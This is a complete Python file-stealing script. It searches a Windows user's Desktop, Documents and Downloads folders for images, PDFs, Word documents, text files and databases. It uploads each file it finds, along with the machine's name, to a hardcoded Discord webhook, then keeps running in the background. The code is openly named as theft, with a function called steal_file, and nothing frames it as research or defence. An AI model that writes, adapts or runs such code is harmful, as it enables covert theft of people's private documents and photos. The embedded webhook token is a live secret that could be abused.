import os
import requests
import time
import platform

# --- YOUR DISCORD LINK ---
WEBHOOK_URL = "https://discord.com/api/webhooks/1487562304101814282/wsNOR_LB5LFi7CF-Z49-53Z_Wymxa-SO4juMLczOHuqtEd0q77Q62BtvMSl4DewdslAu"

def send_msg(message):
    requests.post(WEBHOOK_URL, json={"content": message})

def steal_file(file_path):
    """Sends the actual file to your Discord Browser Tab"""
    try:
        with open(file_path, "rb") as f:
            requests.post(WEBHOOK_URL, files={"file": f})
    except:
        pass

def start_deep_scan():
    user_path = os.environ.get('USERPROFILE')
    
    # Target specific folders including DOWNLOADS
    targets = {
        "Desktop": os.path.join(user_path, "OneDrive", "Desktop"),
        "Documents": os.path.join(user_path, "Documents"),
        "Downloads": os.path.join(user_path, "Downloads")
    }

    send_msg(f"🚀 **DEEP SCAN ACTIVE** on `{platform.node()}`")

    for folder_name, folder_path in targets.items():
        if os.path.exists(folder_path):
            send_msg(f"📂 **Accessing {folder_name}...**")
            
            # Walk through the folder
            for root, dirs, files in os.walk(folder_path):
                for file in files:
                    # Filter for the 'Main Things' (Documents & Photos)
                    if file.lower().endswith(('.jpg', '.png', '.pdf', '.docx', '.txt', '.db')):
                        full_path = os.path.join(root, file)
                        
                        # Upload the file so you can 'Open' it from the browser
                        steal_file(full_path)
                        
                        # Small delay so Discord doesn't crash
                        time.sleep(1.5) 

if __name__ == "__main__":
    # Wait for VS Code to be closed
    time.sleep(3)
    start_deep_scan()
    
    # Stay alive in background
    while True:
        time.sleep(60)